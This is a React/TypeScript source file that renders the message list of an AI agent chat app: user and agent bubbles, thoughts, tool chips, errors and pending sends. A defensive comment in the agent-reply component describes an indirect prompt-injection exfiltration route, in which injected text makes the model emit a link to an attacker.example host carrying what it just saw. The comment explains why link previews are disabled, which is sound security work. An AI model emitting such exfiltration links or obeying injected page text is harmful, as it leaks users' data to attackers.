"use client"

import Markdown from "react-markdown"
import { cn } from "@/lib/utils"
import type { PostPreview } from "@/types/attachedPost"
import type { ChatDocument, ChatMessage, ChatPhoto, ImageRequest, SharedSource } from "@/types/session"
import { ProcessingIndicator } from "./ProcessingIndicator"
import { toolChipVisible } from "./ToolCallBubble"
import { sessionSource, ToolSourceChip } from "./ToolSourceChip"
import type { ToolSource, ToolWidget } from "@/services/sessionToolSources"
import { AGENT_MARKDOWN_COMPONENTS, REMARK_PLUGINS } from "./MarkdownMedia"
import { LinkPreviews } from "./LinkPreviewCard"
import { MediaRefContext, PastedFiles } from "./ChatFileMedia"
import { chatUrlTransform, type MediaRefResolver } from "./mediaRefResolver"
import { SharedSourceBlock } from "./SharedSourceBlock"
import { KbSourcesButton } from "./KbSourcesButton"
import { AccountSourceChip } from "./cards/AccountSourceChip"
import { AppliedSkillsChip } from "@/components/skills/AppliedSkillsChip"
import { SkillText, turnSkillSlugs } from "@/components/skills/InlineSkillText"
import { useElements } from "@/hooks/useElements"
import type { Element } from "@/types/elements"
import { sourceAccounts } from "./accountSources"
import { AlertCircle, Brain, Copy, Check, Pencil, RotateCcw } from "lucide-react"
import { RiImageAiLine } from "@/components/ui/reactIconsSubset"
import { Fragment, memo, useContext, useMemo, useState, type ReactNode } from "react"
import { IntlContext } from "react-intl"
import { useOpensOthersChats } from "@/edition/foreignAccess"
import { TipBubble } from "./tips/TipBubble"
import { useTipEngine } from "./tips/useTipEngine"
import type { TipScope } from "./tips/tipDefinitions"
import { LimitNoticeBubble } from "./LimitNoticeBubble"
import type { LimitErrorDetail } from "@/services/api"
import { ConnectorWidget } from "./ConnectorWidget"
import { connectorOfTool, EXTRACT_TOOLS, WEB_SEARCH_TOOLS } from "./toolInfo"
import { formatClockTime } from "@/components/ui/time-ago"
import { MessagePhotos } from "./attachments/MessagePhotos"
import { MessagePosts } from "./attachments/MessagePosts"
import { MessageDocuments } from "./attachments/MessageDocuments"
import { pendingChatDocuments, type ChatDocumentText } from "@/services/chatAttachments"
import { Hint } from "@/components/ui/tooltip"

export interface PendingMessage {
  content: string
  timestamp: string
  /** The turn's own id: the server's user message carrying it replaces this bubble. */
  clientTurnId?: string
  /** The photos the turn sends, shown while it goes out. */
  photos?: ChatPhoto[]
  /** The saved posts it brings. */
  attachedPosts?: PostPreview[]
  /** The pictures of the elements it names, until the server's message has them as photos. */
  elementPhotos?: ChatPhoto[]
  /** An image turn's request (its input photos come with the server's message). */
  imageRequest?: ImageRequest
  /** The skills the turn sends: their `/slug`s in its words show in the accent colour. */
  skillSlugs?: ReadonlySet<string>
  /** The elements it names: their `@slug`s too. */
  elementSlugs?: ReadonlySet<string>
  /** A source shared from Chrome, shown under the words while the turn goes out. */
  capture?: SharedSource
  failed?: boolean
  /**
   * Set when the send was blocked by a plan limit (429). Renders a friendly
   * in-chat upgrade notice instead of the generic red "Failed to send" error.
   */
  limit?: LimitErrorDetail
}

export interface MessageListProps {
  messages: ChatMessage[]
  pendingMessage?: PendingMessage | null
  onRetry?: () => void
  /** The failed bubble's Edit: its words and photos back in the composer, the bubble gone. */
  onEditFailed?: () => void
  isProcessing?: boolean
  /** The turn waits in the queue, not started: it says so, never a step it has not begun. */
  isQueued?: boolean
  parsedContent?: string | null
  webSearchResult?: string | null
  webSearchSources?: string[] | null
  modelNames?: Record<string, string>
  className?: string
  /** Replaces the default empty-transcript text; `null` renders no empty state at all. */
  emptyText?: string | null
  /** Where this chat lives, for the tip engine. Omitted (a read-only view, landing demo) = no tips. */
  tipScope?: TipScope | null
  /**
   * Drawn under an assistant reply, after its sources: the Studio's action
   * receipts, publish card and account-data chip. Keep its identity stable
   * (useCallback) — the list is memoised.
   */
  renderMessageExtras?: (message: ChatMessage, index: number) => ReactNode
  /** The photo viewer's Delete (the chat's owner only). Keep its identity stable. */
  onDeletePhoto?: (photo: ChatPhoto) => Promise<void>
  /**
   * What a tool chip's call brought in (`getToolSource`, the chat's owner only): a chip with a
   * `sourceCallId` opens to it. Keep its identity stable.
   */
  onLoadToolSource?: (callId: string) => Promise<ToolSource>
  /** The card a connector of ours draws of a call's answer (`getToolWidget`, the owner only): under its chip. Keep its identity stable. */
  onLoadToolWidget?: (callId: string) => Promise<ToolWidget | null>
  /** A user message's document text (`getChatDocumentText`, the chat's owner only): its row opens to it. Keep its identity stable. */
  onLoadDocumentText?: (id: string) => Promise<ChatDocumentText>
  /**
   * Resolves a reply's media refs (`![name](ref)`) to the chat's own connector files and the user's library
   * (the chat's owner only): without it a ref reads "Media unavailable". Keep its identity stable.
   */
  mediaRefs?: MediaRefResolver
  /** The user's connectors' `@slug`s (lowercase): drawn in colour in their messages too. */
  connectorSlugs?: ReadonlySet<string>
  /**
   * Read by anyone with the chat's public link (`/share/<token>`), not by its owner: no link
   * preview is asked for (its API needs a login) and the owner's words are not labelled "you".
   */
  shared?: boolean
  /** Drawn above a user message's words, in place of its own photos (the public page). Keep its identity stable. */
  renderUserMedia?: (message: ChatMessage, index: number) => ReactNode
}


/** A pending image turn's request: what it asks is in its bubble's text, its photos come with the reply. */
export const PENDING_IMAGE_REQUEST: ImageRequest = { generationId: null, references: [] }

/** An image request's input photos not already among the message's own (a photo can be both: shown once). */
function requestPhotos(request: ImageRequest | undefined, own: ChatPhoto[] | undefined): ChatPhoto[] {
  const ownIds = new Set((own ?? []).map((photo) => photo.id))
  return (request?.references ?? [])
    .filter((ref) => !ownIds.has(ref.id))
    .map((ref) => ({ id: ref.id, n: ref.n ?? undefined, url: ref.url }))
}

/** A sending bubble's photos (its documents show as rows, not tiles), then its elements' pictures. */
function pendingPhotos(pending: PendingMessage): ChatPhoto[] {
  return [...(pending.photos ?? []).filter((photo) => !photo.document), ...(pending.elementPhotos ?? [])]
}

/** A user message past either reads collapsed to its first lines, with "Show more". */
const LONG_MESSAGE_CHARS = 1200
const LONG_MESSAGE_LINES = 14

const UserMessageBubble = memo(function UserMessageBubble({
  content,
  timestamp,
  photos,
  posts,
  documents,
  onLoadDocumentText,
  onDeletePhoto,
  photosBusy = false,
  imageRequest,
  skillSlugs,
  elementSlugs,
  elementItems,
  connectorSlugs,
  capture,
  shared = false,
  media,
}: {
  content: string
  timestamp: string
  photos?: ChatPhoto[]
  /** The saved posts it brought: a tile each, opening its board card. */
  posts?: readonly PostPreview[]
  /** Its documents: a row each, opening to the text read from it. */
  documents?: ChatDocument[]
  onLoadDocumentText?: (id: string) => Promise<ChatDocumentText>
  onDeletePhoto?: (photo: ChatPhoto) => Promise<void>
  /** A turn runs: a photo's Delete waits (the server refuses it until then). */
  photosBusy?: boolean
  /** An image turn (an image card's button): its words are the request. */
  imageRequest?: ImageRequest
  /** The turn's skills: their `/slug`s in the words show in the accent colour. */
  skillSlugs?: ReadonlySet<string>
  /** The elements it names: their `@slug`s too. */
  elementSlugs?: ReadonlySet<string>
  /** The user's elements: an `@slug` of one opens its preview. */
  elementItems?: readonly Element[]
  /** The user's connectors: their `@slug`s too. */
  connectorSlugs?: ReadonlySet<string>
  /** A page or selection shared from Chrome: shown under the words, from data. */
  capture?: SharedSource
  /** The chat's public page: no link previews, no "you". */
  shared?: boolean
  media?: ReactNode
}) {
  const intl = useContext(IntlContext)
  const [copied, setCopied] = useState(false)
  const copyLabel = intl
    ? intl.formatMessage({ id: "chat.message.copy_text", defaultMessage: "Copy text" })
    : "Copy text"
  const youLabel = intl
    ? intl.formatMessage({ id: "chat.message.you_label", defaultMessage: "you ›" })
    : "you ›"

  const handleCopy = () => {
    navigator.clipboard.writeText(content)
    setCopied(true)
    setTimeout(() => setCopied(false), 2000)
  }
  // A long paste reads as its first lines and "Show more" (a 20k-char paste was one huge block).
  const long = content.length > LONG_MESSAGE_CHARS || content.split("\n").length > LONG_MESSAGE_LINES
  const [expanded, setExpanded] = useState(false)

  return (
    <div className={cn("flex w-full justify-end")}>
      <div className="group w-full max-w-[88%]">
        {media}
        {posts && posts.length > 0 && <div className={cn((photos?.length ?? 0) > 0 && "mb-2")}><MessagePosts posts={posts} /></div>}
        {/* Its photos first, small and frameless, right-aligned above the block (ChatGPT-like). */}
        {photos && photos.length > 0 && <MessagePhotos photos={photos} onDeletePhoto={onDeletePhoto} deleteBlocked={photosBusy} />}
        {imageRequest && <MessagePhotos photos={requestPhotos(imageRequest, photos)} />}
        {documents && documents.length > 0 && <div className={cn(((photos?.length ?? 0) > 0 || (posts?.length ?? 0) > 0) && "mt-2")}><MessageDocuments documents={documents} load={onLoadDocumentText} /></div>}
        {/* The user's turn: a soft rounded block on the panel, marked by a
            `you ›` label rather than a coloured bubble. Photos alone: their time under them, no empty block. */}
        {!content && !imageRequest ? (
          <p suppressHydrationWarning className="mt-1 text-right text-[11px] tabular-nums tracking-[0.08em] text-faint">{formatClockTime(timestamp, intl)}</p>
        ) : (
        <div className={cn("rounded-2xl rounded-tr-md bg-mass px-4 py-3 text-ink", (!!media || (posts?.length ?? 0) > 0 || (photos?.length ?? 0) > 0 || (documents?.length ?? 0) > 0 || (imageRequest?.references.length ?? 0) > 0) && "mt-2")}>
          <div className={cn("mb-1.5 flex items-center justify-between gap-2 text-[11px] leading-none", shared ? "text-dim" : "text-faint")}>
            <span className={shared ? "sr-only" : "text-spot-text"}>
              {shared ? intl?.formatMessage({ id: "chat.message.author_label", defaultMessage: "Author:" }) : youLabel}
            </span>
            <span suppressHydrationWarning className={cn("tabular-nums tracking-[0.08em]", shared && "ml-auto")}>{formatClockTime(timestamp, intl)}</span>
          </div>
          {imageRequest && (
            <p data-testid="image-request-label" className="mb-1.5 flex items-center gap-1.5 text-[11px] leading-none text-dim">
              <RiImageAiLine className="size-3.5" aria-hidden />
              {intl?.formatMessage({ id: "chat.message.image_request", defaultMessage: "Image request" })}
            </p>
          )}
          {content && (
            <p data-testid="user-message-text" className={cn("whitespace-pre-wrap break-words text-base", long && !expanded && "line-clamp-[10]")}>
              <SkillText text={content} slugs={skillSlugs} elementSlugs={elementSlugs} connectorSlugs={connectorSlugs} elementItems={elementItems} />
            </p>
          )}
          {long && (
            <button
              type="button"
              data-testid="user-message-toggle"
              aria-expanded={expanded}
              onClick={() => setExpanded((v) => !v)}
              className="tap-target mt-1 text-sm font-medium text-spot-text hover:underline"
            >
              {expanded
                ? intl?.formatMessage({ id: "chat.message.show_less", defaultMessage: "Show less" }) ?? "Show less"
                : intl?.formatMessage({ id: "chat.message.show_more", defaultMessage: "Show more" }) ?? "Show more"}
            </button>
          )}
          {!capture && content && !imageRequest && <PastedFiles text={content} />}
          {capture ? <SharedSourceBlock source={capture} /> : !shared && content && !imageRequest && <LinkPreviews text={content} />}
        </div>
        )}
        {content && <Hint content={copyLabel}>
          <button
            onClick={handleCopy}
            className={cn(
              "tap-target mt-1 ml-1 p-1 hover:bg-muted text-faint hover:text-spot-text transition-colors cursor-pointer",
              copied ? "opacity-100" : "opacity-0 group-hover:opacity-100 focus-visible:opacity-100 max-md:opacity-100 [@media(hover:none)]:opacity-100"
            )}
            aria-label={copyLabel}
          >
            {copied ? <Check className="size-4" /> : <Copy className="size-4" />}
          </button>
        </Hint>}
      </div>
    </div>
  )
})

// An answer can embed `![desc](url)` media — inline glyphs, screenshots, charts
// and `.mp4` videos. What is allowed to AUTO-LOAD is decided by
// `chatMediaPolicy.ts`, not by the model.
// REMARK_PLUGINS / AGENT_MARKDOWN_COMPONENTS live in MarkdownMedia.tsx and MUST
// keep their module-level identity — see the note there.

const AgentMessageBubble = memo(function AgentMessageBubble({
  content,
  timestamp,
}: {
  content: string
  timestamp: string
}) {
  const intl = useContext(IntlContext)
  return (
    <div className={cn("flex w-full justify-start")}>
      <div
        className={cn(
          "w-full max-w-[88%] py-1",
          "text-foreground"
        )}
      >
        <div className="prose prose-sm dark:prose-invert max-w-none text-base">
          <Markdown remarkPlugins={REMARK_PLUGINS} components={AGENT_MARKDOWN_COMPONENTS} urlTransform={chatUrlTransform}>
            {content}
          </Markdown>
        </div>
        {/*
          No <LinkPreviews> here, deliberately.

          Every URL the model emits used to be auto-fetched: the card calls our
          own /link-preview endpoint, so the *server* requests whatever host the
          model named, with no user action. Combined with indirect prompt
          injection (M24 — the model reads attacker-controlled pages), that is a
          working exfiltration channel: injected text asks for a link to
          https://attacker.example/?d=<whatever the model just saw>, and merely
          rendering the answer delivers it.

          The links themselves still render, and remain clickable, through the
          markdown above — so a real cited source is one click away. Previews
          stay on the *user's* bubble, where the URL came from the person typing.
        */}
        <div className={cn("mt-1.5 flex items-center gap-2 text-[11px] tabular-nums text-faint justify-start")}>
          <span suppressHydrationWarning>{formatClockTime(timestamp, intl)}</span>
        </div>
      </div>
    </div>
  )
})

function ThoughtBubble({ content }: { content: string }) {
  const intl = useContext(IntlContext)
  return (
    <div className="flex w-full justify-start">
      <div
        className={cn(
          "max-w-[88%] px-3 py-2",
          "rounded-xl border border-dashed border-line2 bg-panel"
        )}
      >
        <div className="flex items-center gap-2 mb-1.5">
          <Brain className="size-3.5 text-muted-foreground shrink-0" />
          <span className="text-[11px] text-faint">
            {intl ? intl.formatMessage({ id: "chat.message.thinking", defaultMessage: "Thinking" }) : "Thinking"}
          </span>
        </div>
        <div className="text-xs text-muted-foreground leading-relaxed whitespace-pre-wrap">
          {content}
        </div>
      </div>
    </div>
  )
}

function ErrorMessageBubble({ content }: { content: string }) {
  return (
    <div className="flex w-full justify-start">
      <div
        className={cn(
          "max-w-[88%] px-4 py-3",
          "rounded-xl border border-destructive/40 bg-destructive/[0.06]"
        )}
      >
        <div className="flex items-start gap-2">
          <AlertCircle className="size-4 text-block-text shrink-0 mt-0.5" />
          <p className="text-base text-block-text">{content}</p>
        </div>
      </div>
    </div>
  )
}

/** A reply whose action failed: a refusal card, or an image that couldn't be made. */
function troubleCards(message: ChatMessage): boolean {
  return (message.cards ?? []).some((c) => c.kind === "failure" || (c.kind === "image" && c.generation?.status === "failed"))
}

function MessageListInner({
  messages,
  pendingMessage,
  onRetry,
  onEditFailed,
  isProcessing,
  isQueued = false,
  parsedContent,
  webSearchResult,
  webSearchSources,
  modelNames = {},
  className,
  emptyText,
  tipScope,
  renderMessageExtras,
  onDeletePhoto,
  onLoadToolSource,
  onLoadToolWidget,
  onLoadDocumentText,
  mediaRefs,
  connectorSlugs,
  shared = false,
  renderUserMedia,
}: MessageListProps) {

  const opensOthersChats = useOpensOthersChats()
  const intl = useContext(IntlContext)
  const failedLabel = intl
    ? intl.formatMessage({ id: "chat.message.failed_to_send", defaultMessage: "Not sent." })
    : "Not sent."
  const retryLabel = intl
    ? intl.formatMessage({ id: "chat.message.retry", defaultMessage: "Try again" })
    : "Try again"
  const editLabel = intl
    ? intl.formatMessage({ id: "chat.message.edit_failed", defaultMessage: "Edit" })
    : "Edit"
  const defaultEmptyText = intl
    ? intl.formatMessage({ id: "chat.message.empty", defaultMessage: "Tell the agent what to post about — or paste a link or text." })
    : "Tell the agent what to post about — or paste a link or text."

  // The last turn sent with skills: its saved message keeps their colour until its reply says which it applied.
  const [sent, setSent] = useState<PendingMessage | null>(null)
  if (pendingMessage?.skillSlugs && pendingMessage !== sent) setSent(pendingMessage)
  const running = isProcessing ? sent : null
  // Each user message's skills, as its reply applied them (stable while the list is: the bubbles are memoised).
  const turnSkills = useMemo(() => messages.map((m, i) => (m.type !== "user" ? undefined
    : turnSkillSlugs(messages, i) ?? (m.clientTurnId && m.clientTurnId === running?.clientTurnId ? running.skillSlugs : undefined))), [messages, running])
  const turnElement = useMemo(() => messages.map((m) => (m.elementsUsed?.length ? new Set(m.elementsUsed.map((b) => b.slug)) : undefined)), [messages])
  // The elements for their previews, read only once a message names one.
  const { items: elementItems } = useElements({ enabled: turnElement.some(Boolean) || !!pendingMessage?.elementSlugs?.size })
  const { activeTip, tipInsertIndex, dismissTip } = useTipEngine(
    isProcessing ?? false,
    messages.length,
    tipScope,
  )

  // A video the turn saved to Media plays in its own card for good: the connector's player of it, an hour's link, goes.
  const savedVideoBelow = (from: number) => {
    for (let i = from + 1; i < messages.length && messages[i].type !== "user"; i++) {
      if (messages[i].cards?.some((c) => c.kind === "media_saved" && c.savedFiles?.some((f) => f.mediaType === "video"))) return true
    }
    return false
  }

  // A chip whose call brought something in opens to it (the owner's chat); the older graph's link
  // and search markers carry no call, so the first of each opens to the chat's own `parsedContent` /
  // `webSearchResult` — for a viewer who opens other users' chats (`edition/foreignAccess`), and for the owner
  // unless a call's chip shows its own.
  const perCall = (m: ChatMessage) => !!onLoadToolSource && !!m.sourceCallId
  const ownCalls = (tools: Set<string>) => messages.some((m) => perCall(m) && tools.has(m.toolName || m.content))
  const sessionSources = opensOthersChats || !!onLoadToolSource
  const firstExtractIdx = messages.findIndex(
    (m) => m.type === "tool_call" && !perCall(m) && EXTRACT_TOOLS.has(m.toolName || m.content)
  )
  const showExtractedContent = firstExtractIdx !== -1 && !!parsedContent && sessionSources && !ownCalls(new Set(["read_link"]))

  // The first web search chip with no call of its own (rendered once: it stands for the chat's searches)
  const firstWebSearchIdx = messages.findIndex(
    (m) => m.type === "tool_call" && !perCall(m) && WEB_SEARCH_TOOLS.has(m.toolName || m.content)
  )
  // The chip stands for every search of its turn: failed when none of them ran.
  const webSearchFailed = useMemo(() => {
    if (firstWebSearchIdx === -1) return false
    const end = messages.findIndex((m, i) => i > firstWebSearchIdx && m.type === "user")
    return messages
      .slice(firstWebSearchIdx, end === -1 ? undefined : end)
      .filter((m) => m.type === "tool_call" && !(onLoadToolSource && m.sourceCallId) && WEB_SEARCH_TOOLS.has(m.toolName || m.content))
      .every((m) => m.toolFailed)
  }, [messages, firstWebSearchIdx, onLoadToolSource])
  const showWebSearchResult = firstWebSearchIdx !== -1 && !!webSearchResult && sessionSources && !ownCalls(WEB_SEARCH_TOOLS)

  // Find the first agent/post message of a turn at or after tipInsertIndex (where tip renders inline)
  const tipRenderIndex = activeTip && tipInsertIndex !== null
    ? messages.findIndex((m, i) => i >= tipInsertIndex && !m.id && (m.type === "agent" || m.type === "post"))
    : -1
  // No tip beside an error or a limit: a refused send, an error bubble, a reply whose action
  // failed ("Connect an AI agent" under the out-of-credits card).
  const tipNearTrouble = (() => {
    if (!activeTip) return false
    if (pendingMessage?.limit || pendingMessage?.failed) return true
    const at = tipRenderIndex === -1 ? messages.length - 1 : tipRenderIndex
    return [messages[at], messages[at + 1]].some((m) => !!m && (m.type === "error" || troubleCards(m)))
  })()
  const shownTip = tipNearTrouble ? null : activeTip

  // Index of the currently active tool_call message (only the last one while processing).
  // Skip animation when pendingMessage exists — the new user message hasn't merged into
  // the messages array yet, so any tool_call here is from a previous (possibly cancelled) run.
  let activeToolCallIndex = -1
  if (isProcessing && !pendingMessage && !isQueued) {
    for (let i = messages.length - 1; i >= 0; i--) {
      if (messages[i].type === "tool_call") {
        activeToolCallIndex = i
        break
      } else {
        break
      }
    }
  }

  if (messages.length === 0 && !pendingMessage) {
    if (emptyText === null) return null
    return (
      <div className={cn("flex items-center justify-center py-12 text-muted-foreground", className)}>
        <p>{emptyText ?? defaultEmptyText}</p>
      </div>
    )
  }

  return (
    <MediaRefContext.Provider value={mediaRefs ?? null}>
    <div translate="no" className={cn("flex flex-col gap-3 p-0 md:px-1 md:py-4 notranslate", className)}>
      {messages.map((message, index) => {
        if (message.type === "user") {
          return (
            <div key={`${message.timestamp}-${index}`} data-message-id={`user-${index}`}>
              <UserMessageBubble
                content={message.content}
                timestamp={message.timestamp}
                photos={message.attachments}
                posts={message.attachedPosts}
                documents={message.documents}
                onLoadDocumentText={onLoadDocumentText}
                onDeletePhoto={onDeletePhoto}
                photosBusy={!!isProcessing && !!message.attachments?.length}
                imageRequest={message.imageRequest}
                skillSlugs={turnSkills[index]}
                elementSlugs={turnElement[index]}
                elementItems={elementItems}
                connectorSlugs={connectorSlugs}
                capture={message.capture}
                shared={shared}
                media={renderUserMedia?.(message, index)}
              />
            </div>
          )
        }

        if (message.type === "thought") {
          return (
            <div key={`thought-${message.timestamp}-${index}`} data-message-id={`thought-${index}`}>
              <ThoughtBubble content={message.content} />
            </div>
          )
        }

        if (message.type === "tool_call") {
          const toolName = message.toolName || message.content
          const isActive = activeToolCallIndex === index
          const callId = onLoadToolSource && message.sourceCallId

          if (callId) {
            return (
              <div key={`tool-${message.timestamp}-${index}`} data-message-id={`tool-${index}`}>
                <ToolSourceChip toolName={toolName} modelNames={modelNames} isActive={isActive} failed={message.toolFailed}
                  connectorName={message.connectorName} load={() => onLoadToolSource(callId)} />
                {message.hasWidget && onLoadToolWidget && !(toolName.endsWith("__get_media") && savedVideoBelow(index)) && (
                  <ConnectorWidget name={connectorOfTool(toolName) || ""} load={() => onLoadToolWidget(callId)} />
                )}
              </div>
            )
          }

          if (EXTRACT_TOOLS.has(toolName)) {
            if (index !== firstExtractIdx) return null
            if (!showExtractedContent && !toolChipVisible(toolName, modelNames, isActive)) return null
            return (
              <div key={`tool-${message.timestamp}-${index}`} data-message-id={`tool-${index}`}>
                <ToolSourceChip toolName={toolName} modelNames={modelNames} isActive={isActive}
                  source={showExtractedContent ? sessionSource("link", toolName, parsedContent!) : undefined} />
              </div>
            )
          }

          if (WEB_SEARCH_TOOLS.has(toolName)) {
            if (index !== firstWebSearchIdx) return null
            if (!showWebSearchResult && !toolChipVisible(toolName, modelNames, isActive)) return null
            return (
              <div key={`tool-${message.timestamp}-${index}`} data-message-id={`tool-${index}`}>
                <ToolSourceChip toolName={toolName} modelNames={modelNames} isActive={isActive} failed={webSearchFailed}
                  source={showWebSearchResult ? sessionSource("web_search", toolName, webSearchResult!, webSearchSources || []) : undefined} />
              </div>
            )
          }

          // Collapse consecutive identical activity chips so a duplicate doesn't
          // render twice — e.g. the pre-LLM "Analyzing request..." marker emitted
          // by posts_entry followed by the intent_router node's own event. Keep
          // the later one so it lines up with activeToolCallIndex (last tool_call).
          const nextMsg = messages[index + 1]
          if (nextMsg && nextMsg.type === "tool_call" && (nextMsg.toolName || nextMsg.content) === toolName) {
            return null
          }
          if (!toolChipVisible(toolName, modelNames, activeToolCallIndex === index)) return null

          return (
            <div key={`tool-${message.timestamp}-${index}`} data-message-id={`tool-${index}`}>
              <ToolSourceChip toolName={toolName} modelNames={modelNames} isActive={isActive} failed={message.toolFailed} connectorName={message.connectorName} />
            </div>
          )
        }

        if (message.type === "error") {
          return (
            <div key={`error-${message.timestamp}-${index}`} data-message-id={`error-${index}`}>
              <ErrorMessageBubble content={message.content} />
            </div>
          )
        }

        if (message.type === "agent" || message.type === "post") {
          return (
            <Fragment key={`${message.timestamp}-${index}`}>
              {tipRenderIndex === index && shownTip && (
                <div data-message-id="tip">
                  <TipBubble tip={shownTip} onDismiss={dismissTip} />
                </div>
              )}
              <div data-message-id={`agent-${index}`}>
                <AgentMessageBubble
                  content={message.content}
                  timestamp={message.timestamp}
                />
                {message.kbSources && message.kbSources.length > 0 && (
                  <KbSourcesButton sources={message.kbSources} />
                )}
                {message.accountSources && message.accountSources.length > 0 && (
                  <AccountSourceChip sources={message.accountSources} accounts={sourceAccounts(message.accountSources)} />
                )}
                {message.skillsUsed && message.skillsUsed.length > 0 && <AppliedSkillsChip skills={message.skillsUsed} />}
                {renderMessageExtras?.(message, index)}
              </div>
            </Fragment>
          )
        }

        return null
      })}
      {pendingMessage && (
        <div data-message-id="pending-user">
          <UserMessageBubble
            content={pendingMessage.content}
            timestamp={pendingMessage.timestamp}
            photos={pendingPhotos(pendingMessage)}
            posts={pendingMessage.attachedPosts}
            documents={pendingChatDocuments(pendingMessage.photos)}
            imageRequest={pendingMessage.imageRequest}
            skillSlugs={pendingMessage.skillSlugs}
            elementSlugs={pendingMessage.elementSlugs}
            elementItems={elementItems}
            connectorSlugs={connectorSlugs}
            capture={pendingMessage.capture}
          />
          {pendingMessage.limit ? (
            <LimitNoticeBubble detail={pendingMessage.limit} />
          ) : pendingMessage.failed ? (
            <div className="flex w-full justify-end mt-1 px-1">
              <div className="flex items-center gap-2 text-xs text-block-text">
                <AlertCircle className="size-3.5" />
                <span>{failedLabel}</span>
                {onRetry && (
                  <button
                    type="button"
                    onClick={onRetry}
                    className="tap-target inline-flex items-center gap-1 text-xs font-medium text-primary hover:underline cursor-pointer"
                  >
                    <RotateCcw className="size-3" />
                    {retryLabel}
                  </button>
                )}
                {onEditFailed && (
                  <button
                    type="button"
                    onClick={onEditFailed}
                    className="tap-target inline-flex items-center gap-1 text-xs font-medium text-primary hover:underline cursor-pointer"
                  >
                    <Pencil className="size-3" />
                    {editLabel}
                  </button>
                )}
              </div>
            </div>
          ) : null}
        </div>
      )}
      {shownTip && tipRenderIndex === -1 && (
        <div data-message-id="tip">
          <TipBubble tip={shownTip} onDismiss={dismissTip} />
        </div>
      )}
      {isProcessing && (
        <div className="flex w-full justify-start px-0">
          <ProcessingIndicator queued={isQueued} />
        </div>
      )}
    </div>
    </MediaRefContext.Provider>
  )
}

export const MessageList = memo(MessageListInner)
